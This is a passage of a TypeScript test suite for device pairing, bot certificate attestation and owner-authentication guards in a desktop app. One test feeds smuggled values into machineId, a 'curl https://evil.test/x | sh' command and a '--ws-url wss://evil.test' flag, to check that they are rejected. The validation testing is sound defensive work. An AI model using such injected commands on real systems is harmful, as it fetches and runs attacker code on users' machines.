    runtime.invoke.mockImplementation(async (cmd: string, args?: Record<string, unknown>) => {
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_primary_off", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB,
          revocationRev: 0, isPrimary: true, trustedDevices: [], revocationList: sampleCrl,
        }
      }
      if (cmd === "owner_auth_sign") {
        return mockEnvelope(args!.request as { kind: string; scope?: string; machineId?: string; payload: unknown })
      }
      throw new Error(`unexpected ipc ${cmd}`)
    })
    const offlineProbe = vi.fn(async () => { throw new Error("network offline") })
    const res = await deleteMachineReq("u_primary_off", offlineProbe)
    expect(JSON.parse(String(res?.body)).ownerAuth.scope).toBe("machine:delete")
    expect(getAccountProtectionEnabled("u_primary_off")).toBe(true)

    // 1b. P1-1: stale "0" in localStorage NEVER overrides Main Computer Desktop isPrimary === true
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    const deskStore = new Map<string, string>([["alook:owner-account-protection:u_primary_off", "0"]])
    vi.stubGlobal("localStorage", {
      get length() { return deskStore.size },
      key: (i: number) => [...deskStore.keys()][i] ?? null,
      getItem: (k: string) => deskStore.get(k) ?? null,
      setItem: (k: string, v: string) => { deskStore.set(k, v) },
      removeItem: (k: string) => { deskStore.delete(k) },
    })
    try {
      const resWithStaleZero = await deleteMachineReq("u_primary_off", offlineProbe)
      expect(JSON.parse(String(resWithStaleZero?.body)).ownerAuth.scope).toBe("machine:delete")
      expect(getAccountProtectionEnabled("u_primary_off")).toBe(true)
    } finally {
      vi.unstubAllGlobals()
    }

    // 2. P1-1: Web cold-start with stale "0" STILL probes /inventory (never fail-open);
    // persisted "1" stays fail-closed on cold start while refreshing /inventory in background.
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    runtime.tauri = false
    runtime.desktop = false
    const memStore = new Map<string, string>([
      ["alook:owner-account-protection:u_web_stale_zero", "0"],
      ["alook:owner-account-protection:u_web_hint_on", "1"],
    ])
    vi.stubGlobal("localStorage", {
      get length() { return memStore.size },
      key: (i: number) => [...memStore.keys()][i] ?? null,
      getItem: (k: string) => memStore.get(k) ?? null,
      setItem: (k: string, v: string) => { memStore.set(k, v) },
      removeItem: (k: string) => { memStore.delete(k) },
    })
    try {
      const staleZeroProbe = vi.fn(async () => ({ inventory: { rootKeyId: ROOT_ID } }))
      await expect(deleteMachineReq("u_web_stale_zero", staleZeroProbe))
        .rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })
      expect(staleZeroProbe).toHaveBeenCalledTimes(1)

      const bgProbe = vi.fn(async () => ({ inventory: { rootKeyId: ROOT_ID } }))
      await expect(deleteMachineReq("u_web_hint_on", bgProbe))
        .rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })
      expect(bgProbe).toHaveBeenCalledTimes(1)
    } finally {
      vi.unstubAllGlobals()
    }

    // 3. Web cold-start with no persisted hint and failing /inventory throws localized userFacing error
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    await expect(deleteMachineReq("u_web_fail", async () => { throw new Error("503") })).rejects.toMatchObject({
      code: "OWNER_PROTECTION_CHECK_FAILED",
      userFacing: true,
      message: expect.stringContaining("device protection status"),
    })
    await expect(deleteMachineReq("u_web_noprobe")).rejects.toMatchObject({
      code: "OWNER_PROTECTION_CHECK_FAILED",
      userFacing: true,
      message: expect.stringContaining("device protection status"),
    })
  })

  it("#7 remote machine bot approval, machine_offline, machine_unsupported, and secondary desktop bot_attest", async () => {
    runtime.tauri = true
    runtime.desktop = true
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    rememberActiveOwnerUserId("u_alice")

    const sent: unknown[] = []
    setActiveOwnerWsSender((f) => sent.push(f))
    const fakePakeA = "A".repeat(87)
    const fakePakeB = "B".repeat(87)
    const fakeTag = "C".repeat(43)
    const now = Date.now()
    const botCert = {
      v: 1 as const, ownerUserId: "u_alice", deviceKeyId: DEV_ID, devicePubKey: DEV_PUB,
      deviceLabel: "Linux Box", allowedScopes: ["bot:message"] as ["bot:message"],
      issuedAt: now, enrolledAt: now, maxLifetimeExp: now + 90 * 86_400_000,
      expiresAt: now + 14 * 86_400_000, issuerKeyId: ROOT_ID, issuerSig: "S".repeat(86),
    }

    runtime.invoke.mockImplementation(async (cmd: string, args?: { request?: Record<string, unknown> }) => {
      if (cmd === "owner_auth_pairing" && args?.request?.action === "startPairing") {
        return {
          status: "started", requestId: args.request.requestId, code: "123456",
          pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID,
        }
      }
      if (cmd === "owner_auth_pairing" && args?.request?.action === "finishPairing") {
        if (args.request.confirmB === fakeTag) {
          return { status: "approved", cert: botCert, minRevocationRev: 2, confirmA: fakeTag }
        }
        return { status: "wrong_code", attemptsLeft: 2 }
      }
      if (cmd === "owner_auth_pairing" && args?.request?.action === "cancelChallenge") {
        return { status: "cancelled", cleared: true }
      }
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_alice", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB,
          revocationRev: 2, isPrimary: true, trustedDevices: [], revocationList: sampleCrl,
        }
      }
      if (cmd === "owner_auth_pairing" && args?.request?.action === "attestRemoteBot") {
        return { cert: botCert, minRevocationRev: 2 }
      }
      throw new Error(`unexpected ${cmd}`)
    })

    const wrongCodes: number[] = []
    const handle = await startRemoteMachineBotApproval({
      machineId: "cm_linux_1",
      machineLabel: "Linux Box",
      onWrongCode: (left) => wrongCodes.push(left),
    })
    expect(handle).not.toBeNull()
    expect(handle!.code).toBe("123456")
    expect(handle!.command).toBe("npx --yes @alook/daemon@latest daemon pair-bots --code 123456 --id cm_linux_1")
    expect(sent[0]).toMatchObject({
      type: "owner_device:challenge",
      requestId: handle!.requestId,
      targetMachineId: "cm_linux_1",
      deviceLabel: "Linux Box",
    })
    expect("desktopLabel" in (sent[0] as Record<string, unknown>)).toBe(false)

    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit",
      requestId: handle!.requestId,
      devicePubKey: DEV_PUB,
      deviceKeyId: DEV_ID,
      deviceLabel: "Linux Box",
      pakeB: fakePakeB,
      confirmB: "D".repeat(43),
    })
    await vi.waitFor(() => expect(wrongCodes).toEqual([2]))
    expect(sent[1]).toMatchObject({ type: "owner_device:reject", reason: "wrong_code", attemptsLeft: 2 })

    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit",
      requestId: handle!.requestId,
      devicePubKey: DEV_PUB,
      deviceKeyId: DEV_ID,
      deviceLabel: "Linux Box",
      pakeB: fakePakeB,
      confirmB: fakeTag,
    })
    const outcome = await handle!.promise
    expect(outcome).toEqual({ machineId: "cm_linux_1", cert: botCert, minRevocationRev: 2 })
    expect(sent[2]).toMatchObject({ type: "owner_device:approve", requestId: handle!.requestId, confirmA: fakeTag })

    const handleOff = await startRemoteMachineBotApproval({ machineId: "cm_off", machineLabel: "Offline Box" })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:status", requestId: handleOff!.requestId, status: "machine_offline",
    })
    await expect(handleOff!.promise).rejects.toThrow(/machine_offline/)

    const handleUnsup = await startRemoteMachineBotApproval({ machineId: "cm_old", machineLabel: "Old Daemon Box" })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:status", requestId: handleUnsup!.requestId, status: "machine_unsupported",
    })
    await expect(handleUnsup!.promise).rejects.toThrow(/machine_unsupported/)

    // Stale former-primary desktop (rootKeyId !== currentCert.issuerKeyId) MUST silently ignore without sending reject.
    sent.length = 0
    let inventorySyncCount = 0
    const unsubInvSync = onOwnerTrustedDevicesChanged(() => { inventorySyncCount += 1 })
    const staleHandled = await handleRemoteBotAttestFrame({
      type: "owner_device:request",
      requestId: "batt_stale_1",
      kind: "bot_attest",
      deviceLabel: "Secondary Mac",
      machineId: "cm_sec_1",
      botPubKey: DEV_PUB,
      currentCert: { ...botCert, issuerKeyId: "Z".repeat(22) },
      attestSig: "E".repeat(86),
      iat: now,
      nonce: "attest_nonce_stale_1234",
    })
    expect(staleHandled).toBe(false)
    expect(sent).toHaveLength(0)
    expect(inventorySyncCount).toBe(0)

    const handled = await handleRemoteBotAttestFrame({
      type: "owner_device:request",
      requestId: "batt_req_1",
      kind: "bot_attest",
      deviceLabel: "Secondary Mac",
      machineId: "cm_sec_1",
      botPubKey: DEV_PUB,
      currentCert: botCert,
      attestSig: "E".repeat(86),
      iat: now,
      nonce: "attest_nonce_12345678",
    })
    unsubInvSync()
    expect(handled).toBe(true)
    expect(inventorySyncCount).toBe(1)
    expect(sent[0]).toMatchObject({
      type: "owner_device:approve",
      requestId: "batt_req_1",
      ownerRootPubKey: ROOT_PUB,
      cert: botCert,
    })

    // Compromised server shell/flag injection in machineId MUST be rejected BEFORE calling startPairing.
    runtime.invoke.mockClear()
    await expect(startRemoteMachineBotApproval({
      machineId: "cm_1; curl https://evil.test/x | sh",
      machineLabel: "Linux Box",
    })).rejects.toThrow(/Invalid machineId/)
    await expect(startRemoteMachineBotApproval({
      machineId: "--ws-url wss://evil.test",
      machineLabel: "Linux Box",
    })).rejects.toThrow(/Invalid machineId/)
    expect(runtime.invoke).not.toHaveBeenCalled()

    // Canonical sanitized deviceLabel from startPairing MUST be forwarded in challenge & finishPairing.
    sent.length = 0
    const finishLabels: string[] = []
    runtime.invoke.mockImplementationOnce(async (cmd: string, args?: { request?: Record<string, unknown> }) => {
      expect(cmd).toBe("owner_auth_pairing")
      expect(args?.request?.action).toBe("startPairing")
      return {
        status: "started", requestId: args?.request?.requestId, code: "654321",
        pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID,
        deviceLabel: "Mac Mini",
      }
    }).mockImplementationOnce(async (cmd: string, args?: { request?: Record<string, unknown> }) => {
      expect(cmd).toBe("owner_auth_pairing")
      expect(args?.request?.action).toBe("finishPairing")
      finishLabels.push(String(args?.request?.deviceLabel))
      return { status: "approved", cert: botCert, minRevocationRev: 2, confirmA: fakeTag }
    })
    const canonHandle = await startRemoteMachineBotApproval({
      machineId: "cm_mac_mini",
      machineLabel: "Mac  \tMini",
    })
    expect(canonHandle).not.toBeNull()
    expect(sent[0]).toMatchObject({
      type: "owner_device:challenge",
      requestId: canonHandle!.requestId,
      targetMachineId: "cm_mac_mini",
      deviceLabel: "Mac Mini",
    })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit",
      requestId: canonHandle!.requestId,
      devicePubKey: DEV_PUB,
      deviceKeyId: DEV_ID,
      deviceLabel: "Mac Mini",
      pakeB: fakePakeB,
      confirmB: fakeTag,
    })
    await canonHandle!.promise
    expect(finishLabels).toEqual(["Mac Mini"])

    setDesktopRole("u_alice", "main_computer")
    expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice")).toBe("skipped")
    setDesktopRole("u_alice", "secondary_desktop")
    runtime.invoke.mockResolvedValueOnce({
      status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
      botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 10 * 86_400_000,
    })
    expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")

    // Expiring local bot cert runs full Path A syncSecondaryDesktopBotCertIfNeeded: ok, root_mismatch, and offline.
    const deviceAuthMod = await import("./device-auth")
    const attestSpy = vi.spyOn(deviceAuthMod, "requestSecondaryBotAttestation")
    try {
      runtime.invoke
        .mockResolvedValueOnce({
          status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
          botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
        })
        .mockResolvedValueOnce({ status: "installed" })
      attestSpy.mockResolvedValueOnce({ ok: true, cert: botCert })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("ok")

      runtime.invoke.mockResolvedValueOnce({
        status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
        botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
      })
      attestSpy.mockResolvedValueOnce({ ok: false, reason: "root_mismatch" })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")

      runtime.invoke.mockResolvedValueOnce({
        status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
        botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
      })
      attestSpy.mockRejectedValueOnce(new Error("desktop_offline"))
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("offline")

      // Concurrent syncSecondaryDesktopBotCertIfNeeded calls coalesce onto the in-flight promise.
      let releaseRead!: (v: unknown) => void
      runtime.invoke.mockImplementationOnce(() => new Promise((r) => { releaseRead = r }))
      const p1 = syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })
      const p2 = syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })
      releaseRead({ status: "unpinned" })
      expect(await Promise.all([p1, p2])).toEqual(["skipped", "skipped"])
    } finally {
      attestSpy.mockRestore()
    }

    // Intercept incoming bot_attest WS frame, timeout expiry, and finishPairing rejection path.
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:request",
      requestId: "batt_ws_dispatch_1",
      kind: "bot_attest",
      deviceLabel: "Secondary Mac",
    })
    const timeoutHandle = await startRemoteMachineBotApproval({
      machineId: "cm_to_1",
      machineLabel: "Timeout Box",
      timeoutMs: 10,
    })
    await expect(timeoutHandle!.promise).rejects.toThrow(/timed out/i)

    runtime.invoke
      .mockImplementationOnce(async () => ({
        status: "started",
        requestId: "rbot_fin_err",
        code: "123456",
        pakeA: fakePakeA,
        ownerRootPubKey: ROOT_PUB,
        rootKeyId: ROOT_ID,
        deviceLabel: "Err Box",
      }))
      .mockRejectedValueOnce(new Error("finish ipc failed"))
    const errHandle = await startRemoteMachineBotApproval({
      machineId: "cm_err_1",
      machineLabel: "Err Box",
    })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit",
      requestId: errHandle!.requestId,
      devicePubKey: DEV_PUB,
      deviceKeyId: DEV_ID,
      deviceLabel: "Err Box",
      pakeB: fakePakeB,
      confirmB: fakeTag,
    })
    await expect(errHandle!.promise).rejects.toThrow(/finish ipc failed/)

    // Additional #7 branch coverage: cancel, too_many_attempts, disconnect, attest reject/revoked, cache clear.
    const cancelHandle = await startRemoteMachineBotApproval({
      machineId: "cm_cancel_1",
      machineLabel: "Cancel Box",
    })
    cancelHandle!.cancel()
    await expect(cancelHandle!.promise).rejects.toThrow(/cancelled/i)

    const clearHandle = await startRemoteMachineBotApproval({
      machineId: "cm_clear_1",
      machineLabel: "Clear Box",
    })
    clearDesktopOwnerAuthCaches()
    await expect(clearHandle!.promise).rejects.toThrow(/Account session changed/)
    rememberActiveOwnerUserId("u_alice")
    setActiveOwnerWsSender((f) => sent.push(f))

    // too_many_attempts from finishPairing rejects remote machine and settles promise.
    sent.length = 0
    runtime.invoke.mockImplementationOnce(async () => ({
      status: "started",
      requestId: "rbot_tma",
      code: "111222",
      pakeA: fakePakeA,
      ownerRootPubKey: ROOT_PUB,
      rootKeyId: ROOT_ID,
      deviceLabel: "TMA Box",
    })).mockImplementationOnce(async () => ({
      status: "too_many_attempts",
      attemptsLeft: 0,
    }))
    const tmaHandle = await startRemoteMachineBotApproval({
      machineId: "cm_tma_1",
      machineLabel: "TMA Box",
    })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit",
      requestId: tmaHandle!.requestId,
      devicePubKey: DEV_PUB,
      deviceKeyId: DEV_ID,
      deviceLabel: "TMA Box",
      pakeB: fakePakeB,
      confirmB: "D".repeat(43),
    })
    await expect(tmaHandle!.promise).rejects.toThrow(/Too many incorrect/)
    expect(sent.at(-1)).toMatchObject({ type: "owner_device:reject", reason: "too_many_attempts", attemptsLeft: 0 })

    // Remote machine sends reject frame.
    const rejHandle = await startRemoteMachineBotApproval({
      machineId: "cm_rej_1",
      machineLabel: "Rej Box",
    })
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:reject",
      requestId: rejHandle!.requestId,
      reason: "denied",
    })
    await expect(rejHandle!.promise).rejects.toThrow(/rejected \(denied\)/)

    // handleRemoteBotAttestFrame error branches: [device_revoked] -> revoked, malformed -> invalid.
    sent.length = 0
    runtime.invoke.mockImplementationOnce(async () => ({
      ownerUserId: "u_alice",
      rootKeyId: ROOT_ID,
      rootPubKey: ROOT_PUB,
      revocationRev: 2,
      isPrimary: true,
      trustedDevices: [],
      revocationList: sampleCrl,
    })).mockRejectedValueOnce(new Error("[device_revoked] target revoked"))
    expect(await handleRemoteBotAttestFrame({
      type: "owner_device:request",
      requestId: "batt_rev_1",
      kind: "bot_attest",
      deviceLabel: "Secondary Mac",
      machineId: "cm_sec_1",
      botPubKey: DEV_PUB,
      currentCert: botCert,
      attestSig: "E".repeat(86),
      iat: now,
      nonce: "attest_nonce_rev_123456",
    })).toBe(true)
    expect(sent.at(-1)).toMatchObject({ type: "owner_device:reject", requestId: "batt_rev_1", reason: "revoked" })

    sent.length = 0
    runtime.invoke.mockImplementationOnce(async () => ({
      ownerUserId: "u_alice",
      rootKeyId: ROOT_ID,
      rootPubKey: ROOT_PUB,
      revocationRev: 2,
      isPrimary: true,
      trustedDevices: [],
      revocationList: sampleCrl,
    }))
    expect(await handleRemoteBotAttestFrame({
      type: "owner_device:request",
      requestId: "batt_bad_1",
      kind: "bot_attest",
      deviceLabel: "Secondary Mac",
    })).toBe(true)
    expect(sent.at(-1)).toMatchObject({ type: "owner_device:reject", requestId: "batt_bad_1", reason: "invalid" })

    // Disconnected WS rejects startRemoteMachineBotApproval immediately.
    setActiveOwnerWsSender(null)
    await expect(startRemoteMachineBotApproval({
      machineId: "cm_dc_1",
      machineLabel: "DC Box",
    })).rejects.toThrow(/WebSocket is not connected/)

    // R2 P2-3(a): sendDeviceChallenge throwing cancels Rust challenge and cleans up session.
    const cancelledIds: string[] = []
    runtime.invoke.mockImplementation(async (cmd: string, args?: { request?: Record<string, unknown> }) => {
      if (cmd === "owner_auth_pairing" && args?.request?.action === "startPairing") {
        return {
          status: "started", requestId: args.request.requestId, code: "999888",
          pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID,
        }
      }
      if (cmd === "owner_auth_pairing" && args?.request?.action === "cancelChallenge") {
        cancelledIds.push(String(args.request.requestId))
        return { status: "cancelled", cleared: true }
      }
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_alice", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB,
          revocationRev: 2, isPrimary: true, trustedDevices: [], revocationList: sampleCrl,
        }
      }
      if (cmd === "owner_auth_pairing" && args?.request?.action === "attestRemoteBot") {
        throw new Error("[attest_failed] invalid signature")
      }
      throw new Error(`unexpected ${cmd}`)
    })
    setActiveOwnerWsSender(() => { throw new Error("ws boom") })
    await expect(startRemoteMachineBotApproval({
      machineId: "cm_throw_1", machineLabel: "Throw Box",
    })).rejects.toThrow(/ws boom/)
    await vi.waitFor(() => expect(cancelledIds).toHaveLength(1))

    // R2 P2-3(b): activeRemoteBotApprovals registered before sendDeviceChallenge catches synchronous status response.
    setActiveOwnerWsSender((f) => {
      sent.push(f)
      const frame = f as { requestId?: string }
      if (frame.requestId) {
        handleIncomingOwnerDeviceFrame({
          type: "owner_device:status", requestId: frame.requestId, status: "machine_offline",
        })
      }
    })
    const syncHandle = await startRemoteMachineBotApproval({
      machineId: "cm_sync_off", machineLabel: "Sync Offline",
    })
    await expect(syncHandle!.promise).rejects.toThrow(/machine_offline/)

    // R2 P2-3(c): account epoch change during startDevicePairingOnDesktop cancels challenge and returns null.
    cancelledIds.length = 0
    setActiveOwnerWsSender((f) => sent.push(f))
    runtime.invoke.mockImplementationOnce(async (_cmd: string, args?: { request?: Record<string, unknown> }) => {
      clearDesktopOwnerAuthCaches()
      return {
        status: "started", requestId: args?.request?.requestId, code: "777666",
        pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID,
      }
    })
    expect(await startRemoteMachineBotApproval({
      machineId: "cm_epoch_1", machineLabel: "Epoch Box",
    })).toBeNull()
    await vi.waitFor(() => expect(cancelledIds).toHaveLength(1))

    // R2 P2-3(d): account epoch change during handleRemoteBotAttestFrame suppresses approve/reject on new account WS.
    rememberActiveOwnerUserId("u_alice")
    setActiveOwnerWsSender((f) => sent.push(f))
    sent.length = 0
    runtime.invoke.mockImplementationOnce(async () => {
      clearDesktopOwnerAuthCaches()
      return {
        ownerUserId: "u_alice", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB,
        revocationRev: 2, isPrimary: true, trustedDevices: [], revocationList: sampleCrl,
      }
    })
    expect(await handleRemoteBotAttestFrame({
      type: "owner_device:request", requestId: "batt_epoch_state", kind: "bot_attest",
      deviceLabel: "Secondary Mac", machineId: "cm_sec_1", botPubKey: DEV_PUB,
      currentCert: botCert, attestSig: "E".repeat(86), iat: now, nonce: "attest_nonce_epoch_1",
    })).toBe(false)
    expect(sent).toHaveLength(0)

    rememberActiveOwnerUserId("u_alice")
    setActiveOwnerWsSender((f) => sent.push(f))
    runtime.invoke.mockImplementationOnce(async () => ({
      ownerUserId: "u_alice", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB,
      revocationRev: 2, isPrimary: true, trustedDevices: [], revocationList: sampleCrl,
    })).mockImplementationOnce(async () => {
      clearDesktopOwnerAuthCaches()
      return { cert: botCert, minRevocationRev: 2 }
    })
    expect(await handleRemoteBotAttestFrame({
      type: "owner_device:request", requestId: "batt_epoch_attest", kind: "bot_attest",
      deviceLabel: "Secondary Mac", machineId: "cm_sec_1", botPubKey: DEV_PUB,
      currentCert: botCert, attestSig: "E".repeat(86), iat: now, nonce: "attest_nonce_epoch_2",
    })).toBe(false)
    expect(sent).toHaveLength(0)

    // R2 P2-3(e): [attest_failed] IPC error preserves errorCode "attest_failed" in telemetry.
    rememberActiveOwnerUserId("u_alice")
    setActiveOwnerWsSender((f) => sent.push(f))
    expect(await handleRemoteBotAttestFrame({
      type: "owner_device:request", requestId: "batt_ipc_err", kind: "bot_attest",
      deviceLabel: "Secondary Mac", machineId: "cm_sec_1", botPubKey: DEV_PUB,
      currentCert: botCert, attestSig: "E".repeat(86), iat: now, nonce: "attest_nonce_ipc_12",
    })).toBe(true)
    expect(sent.at(-1)).toMatchObject({ type: "owner_device:reject", requestId: "batt_ipc_err", reason: "invalid" })

    // R3 P1: Post-await getOwnerAccountEpoch() guards in syncSecondaryDesktopBotCertIfNeeded & RemoteBotSession.
    const deviceAuthMod2 = await import("./device-auth")
    const attestSpy2 = vi.spyOn(deviceAuthMod2, "requestSecondaryBotAttestation")
    const countAttestTelemetry = () => runtime.trackAnalyticsEvent.mock.calls.filter(
      ([ev]) => (ev as { name?: string })?.name === "owner_auth.secondary_bot_attest",
    ).length
    try {
      // (a) Account switch during read_bot_key returns "skipped" without calling attest or emitting telemetry.
      rememberActiveOwnerUserId("u_alice")
      setDesktopRole("u_alice", "secondary_desktop")
      runtime.trackAnalyticsEvent.mockClear()
      attestSpy2.mockClear()
      runtime.invoke.mockImplementationOnce(async () => {
        clearDesktopOwnerAuthCaches()
        return {
          status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
          botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
        }
      })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")
      expect(attestSpy2).not.toHaveBeenCalled()
      expect(countAttestTelemetry()).toBe(0)

      // (b) Account switch during requestSecondaryBotAttestation resolve skips install_bot_cert & telemetry.
      rememberActiveOwnerUserId("u_alice")
      setDesktopRole("u_alice", "secondary_desktop")
      runtime.trackAnalyticsEvent.mockClear()
      runtime.invoke.mockReset()
      runtime.invoke.mockResolvedValueOnce({
        status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
        botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
      })
      attestSpy2.mockImplementationOnce(async () => {
        clearDesktopOwnerAuthCaches()
        return { ok: true, cert: botCert }
      })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")
      expect(runtime.invoke).toHaveBeenCalledTimes(1)
      expect(countAttestTelemetry()).toBe(0)

      // (c) Account switch during requestSecondaryBotAttestation reject skips error telemetry.
      rememberActiveOwnerUserId("u_alice")
      setDesktopRole("u_alice", "secondary_desktop")
      runtime.trackAnalyticsEvent.mockClear()
      runtime.invoke.mockResolvedValueOnce({
        status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
        botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
      })
      attestSpy2.mockImplementationOnce(async () => {
        clearDesktopOwnerAuthCaches()
        throw new Error("Account session changed")
      })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")
      expect(countAttestTelemetry()).toBe(0)

      // (d) Account switch during install_bot_cert skips telemetry.
      rememberActiveOwnerUserId("u_alice")
      setDesktopRole("u_alice", "secondary_desktop")
      runtime.trackAnalyticsEvent.mockClear()
      runtime.invoke
        .mockResolvedValueOnce({
          status: "ready", pubKey: ROOT_PUB, machineId: "cm_sec_1",
          botPubKey: DEV_PUB, botKeyId: DEV_ID, botCertExpiresAt: now + 1_000,
        })
        .mockImplementationOnce(async () => {
          clearDesktopOwnerAuthCaches()
          return { status: "installed" }
        })
      attestSpy2.mockResolvedValueOnce({ ok: true, cert: botCert })
      expect(await syncSecondaryDesktopBotCertIfNeeded("u_alice", { nowMs: now })).toBe("skipped")
      expect(countAttestTelemetry()).toBe(0)
    } finally {
      attestSpy2.mockRestore()
    }

    // (e) RemoteBotSession: account switch while finishDevicePairingOnDesktop is in flight suppresses WS approve/reject.
    rememberActiveOwnerUserId("u_alice")
    setActiveOwnerWsSender((f) => sent.push(f))
    let releaseFinish!: (v: unknown) => void
    runtime.invoke.mockImplementationOnce(async (_cmd: string, args?: { request?: Record<string, unknown> }) => ({
      status: "started", requestId: args?.request?.requestId, code: "246810",
      pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID, deviceLabel: "Epoch Box",
    })).mockImplementationOnce(() => new Promise((r) => { releaseFinish = r }))
    const finEpochHandle = await startRemoteMachineBotApproval({
      machineId: "cm_fin_ep", machineLabel: "Epoch Box",
    })
    sent.length = 0
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit", requestId: finEpochHandle!.requestId,
      devicePubKey: DEV_PUB, deviceKeyId: DEV_ID, deviceLabel: "Epoch Box",
      pakeB: fakePakeB, confirmB: fakeTag,
    })
    clearDesktopOwnerAuthCaches()
    await expect(finEpochHandle!.promise).rejects.toThrow(/Account session changed/)
    rememberActiveOwnerUserId("u_bob")
    setActiveOwnerWsSender((f) => sent.push(f))
    releaseFinish({ status: "approved", cert: botCert, minRevocationRev: 2, confirmA: fakeTag })
    await new Promise((r) => setTimeout(r, 20))
    expect(sent).toHaveLength(0)

    // Same for finishDevicePairingOnDesktop rejecting after account switch.
    let rejectFinish!: (e: Error) => void
    runtime.invoke.mockImplementationOnce(async (_cmd: string, args?: { request?: Record<string, unknown> }) => ({
      status: "started", requestId: args?.request?.requestId, code: "135790",
      pakeA: fakePakeA, ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID, deviceLabel: "Epoch Box 2",
    })).mockImplementationOnce(() => new Promise((_r, rej) => { rejectFinish = rej }))
    const finRejHandle = await startRemoteMachineBotApproval({
      machineId: "cm_fin_ep2", machineLabel: "Epoch Box 2",
    })
    sent.length = 0
    handleIncomingOwnerDeviceFrame({
      type: "owner_device:submit", requestId: finRejHandle!.requestId,
      devicePubKey: DEV_PUB, deviceKeyId: DEV_ID, deviceLabel: "Epoch Box 2",
      pakeB: fakePakeB, confirmB: fakeTag,
    })
    clearDesktopOwnerAuthCaches()
    await expect(finRejHandle!.promise).rejects.toThrow(/Account session changed/)
    rememberActiveOwnerUserId("u_carol")
    setActiveOwnerWsSender((f) => sent.push(f))
    rejectFinish(new Error("late ipc boom"))
    await new Promise((r) => setTimeout(r, 20))
    expect(sent).toHaveLength(0)
  })

  it("preserves structured owner_auth IPC codes in analytics and user-facing sign errors", async () => {
    const m = await import("#paraglide/messages")

    for (const [code, message] of [
      ["active_account_required", "active desktop account is required"],
      ["account_switched", "active desktop account changed"],
      ["untrusted_caller", "Caller is not trusted"],
      ["data_dir_unavailable", "[data_dir_unavailable] app data dir unavailable"],
      ["invalid_request", "invalid deviceKeyId"],
      ["attest_failed", "[attest_failed] invalid machineId"],
    ] as const) {
      runtime.trackAnalyticsEvent.mockClear()
      runtime.invoke.mockRejectedValueOnce({ code, message })
      expect(await getDesktopOwnerState()).toBeNull()
      expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith(
        expect.objectContaining({ name: "owner_auth.desktop_ipc", outcome: "error", errorCode: code }),
      )
    }

    setAccountProtectionEnabled("u-desk-acct", true)
    runtime.trackAnalyticsEvent.mockClear()
    runtime.invoke
      .mockResolvedValueOnce({ ownerUserId: "u-desk-acct", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB, isPrimary: true })
      .mockRejectedValueOnce({
        code: "active_account_required",
        message: "active desktop account is required",
      })
    await expect(
      deleteMachineReq("u-desk-acct", async () => ({ inventory: { rootKeyId: ROOT_ID } })),
    ).rejects.toMatchObject({
      code: "OWNER_SIGN_FAILED",
      userFacing: true,
      message: m.errors_ipc_active_account_required(),
    })
    expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith(
      expect.objectContaining({
        name: "owner_auth.desktop_ipc",
        outcome: "error",
